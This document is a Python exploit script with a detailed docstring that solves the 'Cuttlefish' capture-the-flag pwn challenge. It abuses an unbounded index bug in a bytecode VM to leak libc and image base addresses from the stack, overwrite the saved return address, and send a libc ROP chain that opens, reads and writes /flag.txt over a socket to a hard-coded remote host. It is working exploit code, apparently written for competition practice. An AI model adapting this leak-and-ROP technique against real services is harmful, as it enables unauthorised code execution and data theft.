#!/usr/bin/env python3
"""
Cuttlefish (BYPASS CTF) solver.

Bug: cuttlefish's tiny bytecode VM keeps 8 "registers" + a 32-slot "memory"
array on the VM-interpreter's own stack frame (fcn.00001250), laid out at
rsp+0x40 .. rsp+0x140 (registers at rsp+0x00..0x38). Opcodes 0x30 (LOAD_IND)
and 0x31 (STORE_IND) read/write *(rsp+0x40+8*reg[idxreg]) where idxreg's
VALUE is a full unbounded 64-bit attacker-controlled index (no masking,
unlike the in-bounds 0x20/0x21 LOAD_MEM/STORE_MEM which mask to 5 bits).
This gives arbitrary read/write relative to the VM's own rsp, including the
saved return address (rsp_final+0x178, i.e. "idx 39" in this script's
0x40-relative indexing).

Key findings from live probing (see NOTES.md):
  - idx 39 always leaks image_base + 0x1761 (return address of the
    "call fcn.00001250" in main) -- gives image_base for free, no leak math
    needed since it's all rsp-relative to begin with.
  - idx 45 always leaks libc_base + 0x29d90 (a saved return address deep in
    __libc_start_main's call chain) -- gives libc_base for free too, and
    this offset is STABLE (confirmed against the shipped libc.so.6, same
    file as served remotely) regardless of ASLR or the exact launcher env.
  - idx 32..38 and most others >39 are either ld.so-internal values (not
    reliably delta-fixed to libc, since ld.so/libc/libseccomp get their own
    independently-randomized mmap gaps) or genuinely env-dependent
    (envp/auxv region) -- NOT useful as a libc anchor. idx45 is the one
    that matters.
  - The server reads and runs exactly ONE top-level length-prefixed program
    per TCP connection then returns from main (closing the socket) --
    there is NO loop for multiple top-level programs. Everything (leak +
    chain-build + hijack) must happen inside a single VM invocation, using
    the "connection as ALU" pattern: opcode 0x40 (PRINT) sends 8 bytes to
    us, opcode 0x41 (READIN) blocks reading 8 bytes from us. So: print the
    libc leak, let the client compute addresses, then feed the whole ROP
    chain back in via repeated READIN+STORE_IND pairs.
  - The binary itself ships with ZERO ROP gadgets (no pop rdi/rsi/rdx
    anywhere) -- all gadgets come from the leaked libc.so.6.
  - open()/read()/write() are reached directly by address (open/read/write
    are present in libc even though cuttlefish itself only imports
    read/write, not open) -- raw syscalls aren't needed; seccomp allows
    open(2)/openat(257) anyway.
  - fd 6 was the first free fd remotely (0/1/2 = stdio/socket, 3/4/5 were
    taken by whatever the remote launcher pre-opens -- confirmed by
    bisecting fd guesses one per fresh connection, per the vm-pwn skill
    note about wrong-fd reads hanging forever).

Usage: python3 solve.py [host] [port]
"""
import socket
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "20.207.193.56"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 9103

# ---- VM opcode encoders ----
def enc_loadimm(reg, imm):
    return bytes([0x10, reg & 7]) + struct.pack('<q', imm if imm < 2**63 else imm - 2**64)
def enc_loadind(dst, idxreg):
    return bytes([0x30, dst & 7, idxreg & 7])
def enc_storeind(idxreg, srcreg):
    return bytes([0x31, idxreg & 7, srcreg & 7])
def enc_print(reg):
    return bytes([0x40, reg & 7])
def enc_readin(reg):
    return bytes([0x41, reg & 7])
def wrap(p):
    assert len(p) <= 0x800
    return struct.pack('<I', len(p)) + p

# ---- gadgets/functions inside the shipped libc.so.6 ----
OFF_OPEN = 0x114470
OFF_READ = 0x114760
OFF_WRITE = 0x114800
OFF_POP_RDI = 0x2a3e5       # pop rdi ; ret
OFF_POP_RSI = 0x2be51       # pop rsi ; ret
OFF_POP_RDX_RBX = 0x90399   # pop rdx ; pop rbx ; ret
STR_ADDR_OFF = 0x21b100     # scratch inside libc's rw-data segment
BUF_ADDR_OFF = 0x21b200

FD_GUESS = 6  # confirmed against remote; bisect [3,4,5,6,7,...] on a fresh target


def build_chain(libc_base, fd):
    O = lambda off: libc_base + off
    pop_rdi, pop_rsi, pop_rdx_rbx = O(OFF_POP_RDI), O(OFF_POP_RSI), O(OFF_POP_RDX_RBX)
    open_addr, read_addr, write_addr = O(OFF_OPEN), O(OFF_READ), O(OFF_WRITE)
    str_addr, buf_addr = O(STR_ADDR_OFF), O(BUF_ADDR_OFF)
    chain = []
    chain += [pop_rdi, 0, pop_rsi, str_addr, pop_rdx_rbx, 16, 0, read_addr]       # read(0, str_addr, 16) <- "/flag.txt\0"
    chain += [pop_rdi, str_addr, pop_rsi, 0, open_addr]                           # open(str_addr, O_RDONLY)
    chain += [pop_rdi, fd, pop_rsi, buf_addr, pop_rdx_rbx, 300, 0, read_addr]     # read(fd, buf_addr, 300)
    chain += [pop_rdi, 1, pop_rsi, buf_addr, pop_rdx_rbx, 300, 0, write_addr]     # write(1, buf_addr, 300)
    chain += [pop_rdi, 0]
    return chain


def recv_exact(s, n, timeout=5):
    s.settimeout(timeout)
    buf = b''
    t0 = time.time()
    while len(buf) < n and time.time() - t0 < timeout:
        try:
            chunk = s.recv(n - len(buf))
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
    return buf


def main():
    chain_len = len(build_chain(0x7f0000000000, FD_GUESS))
    prog = enc_loadimm(1, 45) + enc_loadind(0, 1) + enc_print(0)  # leak idx45 -> libc_base anchor
    for i in range(chain_len):
        idx = 39 + i
        prog += enc_loadimm(1, idx) + enc_readin(2) + enc_storeind(1, 2)
    data = wrap(prog)

    s = socket.create_connection((HOST, PORT), timeout=8)
    s.sendall(data)
    pre = recv_exact(s, len(b'ink loaded. running.\n') + 8, timeout=5)
    leak45 = struct.unpack('<Q', pre[-8:])[0]
    libc_base = leak45 - 0x29d90
    print("libc_base:", hex(libc_base), "page aligned:", libc_base % 0x1000 == 0, file=sys.stderr)

    chain = build_chain(libc_base, FD_GUESS)
    payload = b''.join(struct.pack('<Q', v & 0xFFFFFFFFFFFFFFFF) for v in chain)
    s.sendall(payload)
    time.sleep(0.3)
    s.sendall(b'/flag.txt\x00\x00\x00\x00\x00\x00\x00')  # 16 bytes, consumed by the read(0,...) in the chain

    s.settimeout(5)
    out = b''
    try:
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            out += chunk
    except socket.timeout:
        pass
    s.close()
    print(out.decode(errors='replace'))


if __name__ == "__main__":
    main()
